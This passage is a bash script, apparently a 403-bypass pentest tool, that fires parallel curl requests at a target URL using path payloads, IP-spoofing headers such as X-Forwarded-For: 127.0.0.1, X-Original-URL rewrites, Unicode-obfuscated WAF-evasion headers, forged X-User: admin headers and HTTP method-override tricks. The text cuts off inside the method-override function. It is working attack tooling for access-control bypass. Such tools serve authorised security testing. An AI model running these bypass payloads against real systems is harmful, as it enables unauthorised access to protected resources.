#!/bin/bash

red='\e[31m'
green='\e[32m'
blue='\e[34m'
BOLD_WHITE='\033[1;97m'
cyan='\e[96m'
yellow='\e[33m'
end='\e[0m'
BOLD='\033[1m'
termwidth="$(tput cols)"
default_method="GET"
method=""
max_jobs=5  # Adjust this to change speed (parallel requests)
headers=()
test_mode="url"
post_data=""
filter_sizes=()
filter_regex=""
timeout=10  # Default timeout in seconds
show_timeouts=true  # Show timeout messages by default
waf_bypass=false  # WAF bypass mode
follow_redirects=false  # Follow redirects
method_bypass_mode=false  # Alternate HTTP methods mode
method_override_mode=false  # _method / X-HTTP-Method-Override mode
method_explicit=false  # Was -m/--method passed by the user?
custom_methods=""  # Comma-separated custom method list for -mb
override_base_method="POST"  # Base method used to smuggle the override
alt_methods=(GET HEAD POST PUT PATCH DELETE OPTIONS TRACE)
override_header_names=("X-HTTP-Method-Override" "X-HTTP-Method" "X-Method-Override")
proxy=""  # Proxy URL (e.g., http://127.0.0.1:8080)
proxy_flag=""



banner() {
    echo -e "${cyan}${BOLD}"
    cat << "EOF"
     _____ ___ ____      ____
    |  ___/ _ \___ \    |  _ \                          
    | |_ | | | |__) |___| |_) |_   _ _ __   __ _ ___ ___
    |  _|| | | |__ <____|  _ <| | | | '_ \ / _` / __/ __|
    | |  | |_| |__) |   | |_) | |_| | |_) | (_| \__ \__ \
    |_|   \___/____/    |____/ \__, | .__/ \__,_|___/___/
                                __/ | |                  
                               |___/|_|                  
          
EOF
    echo -e "${end}"
}

help_usage() {
    echo "Usage: $0 -u <url> [options]"
    echo "Options:"
    echo "  -u, --url        Specify <Target_Url>"
    echo "  -m, --method     Specify Method <POST, PUT, PATCH> (Default, GET)"
    echo "  -d, --data       POST data to send with request (e.g., 'param1=value1&param2=value2')"
    echo "  -H, --header     Add custom header (repeatable)"
    echo "  -p, --proxy      Use HTTP/HTTPS/SOCKS proxy (e.g., http://127.0.0.1:8080)"
    echo "  -fs, --filter-size Filter out responses with specific size"
    echo "                   Use multiple times: -fs 1234 -fs 5678"
    echo "                   OR comma-separated: -fs 1234,5678,9999"
    echo "  -fr, --filter-regex Filter out responses matching regex pattern in body (e.g., -fr 'error|forbidden')"
    echo "  -t, --timeout    Request timeout in seconds (default: 10)"
    echo "  -st, --skip-timeout Skip displaying timeout errors (cleaner output)"
    echo "  -r, --redirects  Follow redirects (curl -L); shows final status code"
    echo "  -a, --all        Run URL encode, header, method-bypass and method-override tests"
    echo "  -wb, --waf-bypass Enable WAF bypass techniques (localhost, obfuscation, etc.)"
    echo "  -mb, --method-bypass Try alternate HTTP methods (GET,HEAD,POST,PUT,PATCH,DELETE,OPTIONS,TRACE)"
    echo "                   against the target. Override the list with --methods"
    echo "  --methods        Comma-separated custom method list to use with -mb"
    echo "                   (e.g. --methods GET,HEAD,PUT)"
    echo "  -mo, --method-override Try _method / X-HTTP-Method-Override style bypasses."
    echo "                   Sends a base request (default POST, see --override-base)"
    echo "                   pretending, via header or param, to be -m/--method (default PUT)"
    echo "  --override-base  Base method to smuggle the override in (default: POST)"
    echo "  -h, --help       Display help and exit"
}

if [[ $# -eq 0 ]]; then
    banner
    echo "[!] Error: use -h/--help for help menu"
    exit 1
fi

while [[ $# -gt 0 ]]; do
    case $1 in
        -u|--url)
            [[ -n $2 && $2 != -* ]] && {
                target=${2%/};
                pat=$(echo $2 | cut -d "/" -f4- );
                base_url=$(echo $2 | cut -d "/" -f1-3);
                shift 2;
            } || { echo "[!] Url is missing"; exit 1; } ;;
        -m|--method)
            [[ -n $2 && $2 != -* ]] && { method=$2; method_explicit=true; shift 2; } || { echo "[!] Method missing"; exit 1; } ;;
        -d|--data)
            [[ -n $2 && $2 != -* ]] && { post_data=$2; shift 2; } || { echo "[!] Data missing"; exit 1; } ;;
        -H|--header)
            [[ -n $2 && $2 != -* ]] && {
                headers+=("-H" "$2")
                shift 2
            } || { echo "[!] Header missing"; exit 1; } ;;
        -p|--proxy)
            [[ -n $2 && $2 != -* ]] && { proxy=$2; shift 2; } || { echo "[!] Proxy missing"; exit 1; } ;;
        -fs|--filter-size)
            [[ -n $2 && $2 != -* ]] && {
                # Support comma-separated values
                IFS=',' read -ra SIZES <<< "$2"
                for size in "${SIZES[@]}"; do
                    filter_sizes+=("$size")
                done
                shift 2
            } || { echo "[!] Filter size missing"; exit 1; } ;;
        -fr|--filter-regex)
            [[ -n $2 && $2 != -* ]] && { filter_regex=$2; shift 2; } || { echo "[!] Filter regex missing"; exit 1; } ;;
        -t|--timeout)
            [[ -n $2 && $2 != -* ]] && { timeout=$2; shift 2; } || { echo "[!] Timeout value missing"; exit 1; } ;;
        -st|--skip-timeout)
            show_timeouts=false
            shift ;;
        -r|--redirects)
            follow_redirects=true
            shift ;;
        -wb|--waf-bypass)
            waf_bypass=true
            shift ;;
        -mb|--method-bypass)
            method_bypass_mode=true
            shift ;;
        --methods)
            [[ -n $2 && $2 != -* ]] && { custom_methods=$2; shift 2; } || { echo "[!] Methods list missing"; exit 1; } ;;
        -mo|--method-override)
            method_override_mode=true
            shift ;;
        --override-base)
            [[ -n $2 && $2 != -* ]] && { override_base_method=$2; shift 2; } || { echo "[!] Override base method missing"; exit 1; } ;;
        -a|--all)
            test_mode="all"
            method_bypass_mode=true
            method_override_mode=true
            shift ;;
        -h|--help)
            banner; help_usage; exit 0; shift ;;
        *) echo "[!] Unknown flag $1"; exit 1 ;;
    esac
done

method=${method:-$default_method}
[[ ! -f "payloads.txt" ]] && { echo -e "${red}[!] payloads.txt not found${end}"; exit 1; }

# Build proxy flag for curl
[[ -n "$proxy" ]] && proxy_flag="--proxy $proxy"

# Custom method list for -mb / --methods
if [[ -n "$custom_methods" ]]; then
    IFS=',' read -ra alt_methods <<< "$(echo "$custom_methods" | tr '[:lower:]' '[:upper:]')"
fi

# Method that -mo/--method-override tries to smuggle in.
# If the user passed -m explicitly, use that; otherwise default to PUT
# (since GET is meaningless as an override target).
if [[ "$method_override_mode" == "true" ]]; then
    if [[ "$method_explicit" == "true" ]]; then
        override_target_method="$method"
    else
        override_target_method="PUT"
    fi
    override_base_method=$(echo "$override_base_method" | tr '[:lower:]' '[:upper:]')
fi

if [[ -n "$pat" ]]; then
    header_bypasses=(
        # 127.0.0.1 variants
        "Client-IP: 127.0.0.1"
        "True-Client-IP: 127.0.0.1"
        "Cluster-Client-IP: 127.0.0.1"
        "X-Real-IP: 127.0.0.1"
        "X-Client-IP: 127.0.0.1"
        "X-Remote-IP: 127.0.0.1"
        "X-Remote-Addr: 127.0.0.1"
        "X-Originating-IP: 127.0.0.1"
        "X-ProxyUser-Ip: 127.0.0.1"
        "X-Forwarded-For: 127.0.0.1"
        "X-Forwarded: 127.0.0.1"
        "X-Forwarded-By: 127.0.0.1"
        "X-Forwarded-Host: 127.0.0.1"
        "X-Forwarded-Port: 80"
        "X-Forwarded-Server: 127.0.0.1"
        "Forwarded-For: 127.0.0.1"
        "Redirect: 127.0.0.1"
        "Referer: 127.0.0.1"
        "X-Custom-IP-Authorization: 127.0.0.1"
        "X-True-IP: 127.0.0.1"
        "X-Host: 127.0.0.1"
        "X-Http-Host-Override: 127.0.0.1"
        # localhost variants
        "Client-IP: localhost"
        "True-Client-IP: localhost"
        "Cluster-Client-IP: localhost"
        "X-Real-IP: localhost"
        "X-Client-IP: localhost"
        "X-Remote-IP: localhost"
        "X-Remote-Addr: localhost"
        "X-Originating-IP: localhost"
        "X-ProxyUser-Ip: localhost"
        "X-Forwarded-For: localhost"
        "X-Forwarded: localhost"
        "X-Forwarded-By: localhost"
        "X-Forwarded-Host: localhost"
        "X-Forwarded-Server: localhost"
        "Forwarded-For: localhost"
        "Redirect: localhost"
        "Referer: localhost"
        "X-Custom-IP-Authorization: localhost"
        "X-True-IP: localhost"
        "X-Host: localhost"
        "X-Http-Host-Override: localhost"
        # Path rewrite headers
        "X-Original-URL: ${pat}"
        "X-Rewrite-URL: ${pat}"
        "X-Original-Uri: ${pat}"
        "X-Rewrite-Uri: ${pat}"
    )

    # WAF Bypass headers using Unicode Normalization (NFKC/NFKD)
    waf_bypass_headers=(
        # ============================================
        # IP SPOOFING - Unicode obfuscated localhost/127.0.0.1
        # ============================================
        
        # Fullwidth localhost
        "X-Forwarded-For: ｌｏｃａｌｈｏｓｔ"
        "X-Real-IP: ｌｏｃａｌｈｏｓｔ"
        "X-Client-IP: ｌｏｃａｌｈｏｓｔ"
        "X-Host: ｌｏｃａｌｈｏｓｔ"
        "X-Forwarded-Host: ｌｏｃａｌｈｏｓｔ"
        "True-Client-IP: ｌｏｃａｌｈｏｓｔ"
        "Client-IP: ｌｏｃａｌｈｏｓｔ"
        
        # Circled numbers for 127.0.0.1
        "X-Forwarded-For: ①②⑦.⓪.⓪.①"
        "X-Real-IP: ①②⑦.⓪.⓪.①"
        "X-Client-IP: ①②⑦.⓪.⓪.①"
        "True-Client-IP: ①②⑦.⓪.⓪.①"
        "Client-IP: ①②⑦.⓪.⓪.①"
        
        # Fullwidth digits for 127.0.0.1
        "X-Forwarded-For: １２７.０.０.１"
        "X-Real-IP: １２７.０.０.１"
        "X-Client-IP: １２７.０.０.１"
        "True-Client-IP: １２７.０.０.１"
        "Client-IP: １２７.０.０.１"
        "X-Host: １２７.０.０.１"
        "X-Forwarded-Host: １２７.０.０.１"
        
        # Ideographic full stop 。 (U+3002) → .
        "X-Forwarded-For: 127。0。0。1"
        "X-Real-IP: 127。0。0。1"
        "X-Client-IP: 127。0。0。1"
        "X-Forwarded-Host: 127。0。0。1"
        
        # Mixed Unicode/ASCII for 127.0.0.1
        "X-Forwarded-For: １２７.0.0.1"
        "X-Real-IP: 127。０。０。１"
        "X-Client-IP: ①②⑦.0.0.1"
        
        # ============================================
        # PATH REWRITING - Unicode obfuscated paths
        # ============================================
        
        # Fullwidth slash ／ (U+FF0F) → /
        "X-Original-URL: ／${pat}"
        "X-Rewrite-URL: ／${pat}"
        "X-Original-Uri: ／${pat}"
        "X-Rewrite-Uri: ／${pat}"
        
        # Double fullwidth slash
        "X-Original-URL: ／／${pat}"
        "X-Rewrite-URL: ／／${pat}"
        
        # Path traversal with ‥ (U+2025) → ..
        "X-Original-URL: ‥／${pat}"
        "X-Rewrite-URL: ‥／‥／${pat}"
        
        # Fraction slash ⁄ (U+2044) → /
        "X-Original-URL: ⁄${pat}"
        "X-Rewrite-URL: ⁄⁄${pat}"
        
        # Fullwidth colon ： (U+FF1A) → :
        "X-Original-URL: http：／／localhost／${pat}"
        "X-Rewrite-URL: http：／／127。0。0。1／${pat}"
        
        # Mixed Unicode paths
        "X-Original-URL: ／／ｌｏｃａｌｈｏｓｔ／${pat}"
        "X-Rewrite-URL: http：／／１２７．０．０．１／${pat}"
        
        # ============================================
        # AUTHENTICATION BYPASS - Unicode usernames
        # ============================================
        
        # Fullwidth 'admin'
        "X-User: ａｄｍｉｎ"
        "X-Username: ａｄｍｉｎ"
        "X-Authenticated-User: ａｄｍｉｎ"
        "X-User-ID: ａｄｍｉｎ"
        
        # Uppercase fullwidth 'ADMIN'
        "X-User: ＡＤＭＩＮ"
        "X-Username: ＡＤＭＩＮ"
        
        # Business logic bypass - ª (U+00AA) → a
        "X-User: ªdmin"
        "X-Username: ªdmin"
        "X-Authenticated-User: ªdmin"
        
        # º (U+00BA) → o
        "X-User: adminºr"
        "X-Username: rººt"
        
        # ============================================
        # PROTOCOL/SCHEME BYPASS
        # ============================================
        
        # Fullwidth protocols
        "X-Forwarded-Proto: ｈｔｔｐｓ"
        "X-Forwarded-Scheme: ｈｔｔｐｓ"
        "X-URL-Scheme: ｈｔｔｐｓ"
        
        # ============================================
        # MIXED COMPLEX BYPASSES
        # ============================================
        
        # Complex IP + Path
        "X-Forwarded-For: ｌｏｃａｌｈｏｓｔ|X-Original-URL: ／${pat}"
        "X-Real-IP: １２７。０。０。１|X-Rewrite-URL: ／／${pat}"
        
        # Auth + IP
        "X-User: ａｄｍｉｎ|X-Forwarded-For: ①②⑦.⓪.⓪.①"
    )
fi

should_filter_size() {
    local size="$1"
    for filter_size in "${filter_sizes[@]}"; do
        if [[ "$size" == "$filter_size" ]]; then
            return 0  # True, should filter
        fi
    done
    return 1  # False, should not filter
}

run_check() {
    local p="$1"
    local current_p=$(echo "$p" | sed "s|\${pat}|$pat|g")
    local path_is_is_flag=""
    local redirect_flag=""
    local temp_body=""

    # Enable --path-as-is only when curl would normalize the path
    if [[ "$current_p" =~ (//|/\.\./|\.\./|%2e|%252e|%2f|\\|;) ]]; then
        path_is_is_flag="--path-as-is"
    fi

    # Enable redirect following if -r flag is set
    [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"

    # Create temp file for body if regex filter is enabled
    if [[ -n "$filter_regex" ]]; then
        temp_body=$(mktemp)
    fi

    # Build curl command with conditional data flag
    if [[ -n "$post_data" ]]; then
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag $path_is_is_flag "${headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}${current_p}" -X "$method" -d "$post_data" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag $path_is_is_flag "${headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}${current_p}" -X "$method" -d "$post_data" -H "User-Agent: Mozilla/5.0")
        fi
    else
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag $path_is_is_flag "${headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}${current_p}" -X "$method" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag $path_is_is_flag "${headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}${current_p}" -X "$method" -H "User-Agent: Mozilla/5.0")
        fi
    fi

    local st=$(echo "$res" | cut -d'|' -f1)
    local len=$(echo "$res" | cut -d'|' -f2)
    local redir_url=$(echo "$res" | cut -d'|' -f3)

    # Check for timeout (curl returns 000 or empty on timeout)
    if [[ -z "$st" || "$st" == "000" ]]; then
        [[ -n "$temp_body" ]] && rm -f "$temp_body"
        if [[ "$show_timeouts" == "true" ]]; then
            echo -e "Payload [ ${yellow}${current_p}${end} ]: ${red}TIMEOUT (${timeout}s)${end}"
        fi
        return
    fi

    # Filter by regex pattern in body
    if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
        if grep -qiE "$filter_regex" "$temp_body"; then
            rm -f "$temp_body"
            return
        fi
        rm -f "$temp_body"
    fi

    # Filter out responses with specified sizes
    if should_filter_size "$len"; then
        return
    fi

    if [[ "$st" =~ ^2 ]]; then
        color="${green}"
    elif [[ "$st" =~ ^3 ]]; then
        color="${yellow}"
    elif [[ "$st" =~ 405 || "$st" =~ 401 || "$st" =~ 429 ]]; then
        color="${blue}"
    elif [[ "$st" =~ ^4[0-9]{2}$ ]]; then
        color="${red}"
    else
        color="${cyan}"
    fi

    # Build redirect info string if applicable
    local redir_info=""
    if [[ "$follow_redirects" == "true" && -n "$redir_url" ]]; then
        redir_info=" → ${cyan}${redir_url}${end}"
    fi

    echo -e "Payload [ ${yellow}${current_p}${end} ]: ${color}Status: $st, Length: $len${end}${redir_info}"

    if [[ "$st" =~ ^2 ]]; then
        local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
        echo -e "╭${line}╮"
        echo -e " Payload [ ${yellow}${current_p}${end} ]:"
        echo -e " METHOD: '${cyan}${method}${end}'"
        [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
        if [[ -n "$post_data" ]]; then
            echo -e " DATA: '${cyan}${post_data}${end}'"
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag $path_is_is_flag -X $method '${target}${current_p}' ${headers[*]} -d '${post_data}' -H 'User-Agent: Mozilla/5.0'${end}"
        else
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag $path_is_is_flag -X $method '${target}${current_p}' ${headers[*]} -H 'User-Agent: Mozilla/5.0'${end}"
        fi
        echo -e "╰${line}╯"
    fi
}

run_header_check() {
    local header="$1"
    local current_header=$(echo "$header" | sed "s|\${pat}|$pat|g")
    local redirect_flag=""
    local temp_body=""

    if [[ "$current_header" =~ ^X-(Original|Rewrite)-(URL|Uri): ]]; then
        local test_url="${base_url}/"
        local header_value=$(echo "$current_header" | cut -d':' -f2- | sed 's/^ //')
    else
        local test_url="${target}"
        local header_value=$(echo "$current_header" | cut -d':' -f2- | sed 's/^ //')
    fi

    # Enable redirect following if -r flag is set
    [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"

    # Create temp file for body if regex filter is enabled
    if [[ -n "$filter_regex" ]]; then
        temp_body=$(mktemp)
    fi

    # Build curl command with conditional data flag
    if [[ -n "$post_data" ]]; then
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" -H "$current_header" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$test_url" -X "$method" -d "$post_data" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" -H "$current_header" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$test_url" -X "$method" -d "$post_data" -H "User-Agent: Mozilla/5.0")
        fi
    else
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" -H "$current_header" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$test_url" -X "$method" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" -H "$current_header" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$test_url" -X "$method" -H "User-Agent: Mozilla/5.0")
        fi
    fi

    local st=$(echo "$res" | cut -d'|' -f1)
    local len=$(echo "$res" | cut -d'|' -f2)
    local redir_url=$(echo "$res" | cut -d'|' -f3)

    # Check for timeout (curl returns 000 or empty on timeout)
    if [[ -z "$st" || "$st" == "000" ]]; then
        [[ -n "$temp_body" ]] && rm -f "$temp_body"
        if [[ "$show_timeouts" == "true" ]]; then
            echo -e "Header [ ${yellow}${current_header}${end} ]: ${red}TIMEOUT (${timeout}s)${end}"
        fi
        return
    fi

    # Filter by regex pattern in body
    if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
        if grep -qiE "$filter_regex" "$temp_body"; then
            rm -f "$temp_body"
            return
        fi
        rm -f "$temp_body"
    fi

    # Filter out responses with specified sizes
    if should_filter_size "$len"; then
        return
    fi

    if [[ "$st" =~ ^2 ]]; then
        color="${green}"
    elif [[ "$st" =~ ^3 ]]; then
        color="${yellow}"
    elif [[ "$st" =~ ^4 ]]; then
        color="${red}"
    else
        color="${cyan}"
    fi

    # Build redirect info string if applicable
    local redir_info=""
    if [[ "$follow_redirects" == "true" && -n "$redir_url" ]]; then
        redir_info=" → ${cyan}${redir_url}${end}"
    fi

    echo -e "Header [ ${yellow}${current_header}${end} ]: ${color}Status: $st, Length: $len${end}${redir_info}"

    if [[ "$st" =~ ^2 ]]; then
        local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
        echo -e "╭${line}╮"
        echo -e " Header [ ${yellow}${current_header}${end} ]:"
        echo -e " METHOD: '${cyan}${method}${end}'"
        [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
        if [[ "$current_header" =~ ^X-(Original|Rewrite)-(URL|Uri): ]]; then
            echo -e " URL: '${cyan}${base_url}/${end}'"
        else
            echo -e " URL: '${cyan}${target}${end}'"
        fi
        if [[ -n "$post_data" ]]; then
            echo -e " DATA: '${cyan}${post_data}${end}'"
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag -X $method '${test_url}' ${headers[*]} -H '$current_header' -d '${post_data}' -H 'User-Agent: Mozilla/5.0'${end}"
        else
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag -X $method '${test_url}' ${headers[*]} -H '$current_header' -H 'User-Agent: Mozilla/5.0'${end}"
        fi
        echo -e "╰${line}╯"
    fi
}

run_method_check() {
    local m="$1"
    local redirect_flag=""
    local temp_body=""

    [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"

    if [[ -n "$filter_regex" ]]; then
        temp_body=$(mktemp)
    fi

    if [[ -n "$post_data" ]]; then
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}" -X "$m" -d "$post_data" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}" -X "$m" -d "$post_data" -H "User-Agent: Mozilla/5.0")
        fi
    else
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}" -X "$m" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag "${headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${target}" -X "$m" -H "User-Agent: Mozilla/5.0")
        fi
    fi

    local st=$(echo "$res" | cut -d'|' -f1)
    local len=$(echo "$res" | cut -d'|' -f2)
    local redir_url=$(echo "$res" | cut -d'|' -f3)

    if [[ -z "$st" || "$st" == "000" ]]; then
        [[ -n "$temp_body" ]] && rm -f "$temp_body"
        if [[ "$show_timeouts" == "true" ]]; then
            echo -e "Method [ ${yellow}${m}${end} ]: ${red}TIMEOUT (${timeout}s)${end}"
        fi
        return
    fi

    if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
        if grep -qiE "$filter_regex" "$temp_body"; then
            rm -f "$temp_body"
            return
        fi
        rm -f "$temp_body"
    fi

    if should_filter_size "$len"; then
        return
    fi

    if [[ "$st" =~ ^2 ]]; then
        color="${green}"
    elif [[ "$st" =~ ^3 ]]; then
        color="${yellow}"
    elif [[ "$st" =~ 405 || "$st" =~ 401 || "$st" =~ 429 ]]; then
        color="${blue}"
    elif [[ "$st" =~ ^4[0-9]{2}$ ]]; then
        color="${red}"
    else
        color="${cyan}"
    fi

    local redir_info=""
    if [[ "$follow_redirects" == "true" && -n "$redir_url" ]]; then
        redir_info=" → ${cyan}${redir_url}${end}"
    fi

    echo -e "Method [ ${yellow}${m}${end} ]: ${color}Status: $st, Length: $len${end}${redir_info}"

    if [[ "$st" =~ ^2 ]]; then
        local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
        echo -e "╭${line}╮"
        echo -e " Method [ ${yellow}${m}${end} ]:"
        [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
        echo -e " URL: '${cyan}${target}${end}'"
        if [[ -n "$post_data" ]]; then
            echo -e " DATA: '${cyan}${post_data}${end}'"
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag -X $m '${target}' ${headers[*]} -d '${post_data}' -H 'User-Agent: Mozilla/5.0'${end}"
        else
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag -X $m '${target}' ${headers[*]} -H 'User-Agent: Mozilla/5.0'${end}"
        fi
        echo -e "╰${line}╯"
    fi
}

method_bypass() {
    echo -e "${blue}+----------------------------+${end}"
    echo -e "${cyan}|[+] Method Bypass (Parallel)|${end}"
    echo -e "${blue}+----------------------------+${end}"
    echo -e "${yellow}[i] Methods: ${alt_methods[*]}${end}"
    [[ -n "$proxy" ]] && echo -e "${yellow}[i] Proxy: ${proxy}${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    for m in "${alt_methods[@]}"; do
        [[ -z "$m" ]] && continue

        run_method_check "$m" &

        if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
            wait -n
        fi
    done

    wait
}

run_override_check() {
    local kind="$1"   # header | param | query
    local name="$2"   # header name, or "_method" for param/query
    local req_method="$override_base_method"
    local req_url="$target"
    local req_data="$post_data"
    local override_headers=("${headers[@]}")
    local label=""
    local redirect_flag=""
    local temp_body=""

    case "$kind" in
        header)
            override_headers+=("-H" "${name}: ${override_target_method}")
            label="Header [ ${name}: ${override_target_method} ] via ${req_method}"
            ;;
        param)
            if [[ -n "$req_data" ]]; then
                req_data="${req_data}&_method=${override_target_method}"
            else
                req_data="_method=${override_target_method}"
            fi
            label="Body param [ _method=${override_target_method} ] via ${req_method}"
            ;;
        query)
            if [[ "$req_url" == *\?* ]]; then
                req_url="${req_url}&_method=${override_target_method}"
            else
                req_url="${req_url}?_method=${override_target_method}"
            fi
            label="Query param [ _method=${override_target_method} ] via ${req_method}"
            ;;
    esac

    [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"

    if [[ -n "$filter_regex" ]]; then
        temp_body=$(mktemp)
    fi

    if [[ -n "$req_data" ]]; then
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag "${override_headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${req_url}" -X "$req_method" -d "$req_data" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag "${override_headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${req_url}" -X "$req_method" -d "$req_data" -H "User-Agent: Mozilla/5.0")
        fi
    else
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $proxy_flag "${override_headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${req_url}" -X "$req_method" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $proxy_flag "${override_headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "${req_url}" -X "$req_method" -H "User-Agent: Mozilla/5.0")
        fi
    fi

    local st=$(echo "$res" | cut -d'|' -f1)
    local len=$(echo "$res" | cut -d'|' -f2)
    local redir_url=$(echo "$res" | cut -d'|' -f3)

    if [[ -z "$st" || "$st" == "000" ]]; then
        [[ -n "$temp_body" ]] && rm -f "$temp_body"
        if [[ "$show_timeouts" == "true" ]]; then
            echo -e "${label}: ${red}TIMEOUT (${timeout}s)${end}"
        fi
        return
    fi

    if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
        if grep -qiE "$filter_regex" "$temp_body"; then
            rm -f "$temp_body"
            return
        fi
        rm -f "$temp_body"
    fi

    if should_filter_size "$len"; then
        return
    fi

    if [[ "$st" =~ ^2 ]]; then
        color="${green}"
    elif [[ "$st" =~ ^3 ]]; then
        color="${yellow}"
    elif [[ "$st" =~ 405 || "$st" =~ 401 || "$st" =~ 429 ]]; then
        color="${blue}"
    elif [[ "$st" =~ ^4[0-9]{2}$ ]]; then
        color="${red}"
    else
        color="${cyan}"
    fi

    local redir_info=""
    if [[ "$follow_redirects" == "true" && -n "$redir_url" ]]; then
        redir_info=" → ${cyan}${redir_url}${end}"
    fi

    echo -e "${yellow}${label}${end}: ${color}Status: $st, Length: $len${end}${redir_info}"

    if [[ "$st" =~ ^2 ]]; then
        local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
        echo -e "╭${line}╮"
        echo -e " ${yellow}${label}${end}"
        [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
        echo -e " URL: '${cyan}${req_url}${end}'"
        if [[ -n "$req_data" ]]; then
            echo -e " DATA: '${cyan}${req_data}${end}'"
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag -X $req_method '${req_url}' ${override_headers[*]} -d '${req_data}' -H 'User-Agent: Mozilla/5.0'${end}"
        else
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $proxy_flag -X $req_method '${req_url}' ${override_headers[*]} -H 'User-Agent: Mozilla/5.0'${end}"
        fi
        echo -e "╰${line}╯"
    fi
}

method_override_bypass() {
    echo -e "${blue}+-------------------------------------+${end}"
    echo -e "${cyan}|[+] Method Override Bypass (Parallel)|${end}"
    echo -e "${blue}+-------------------------------------+${end}"
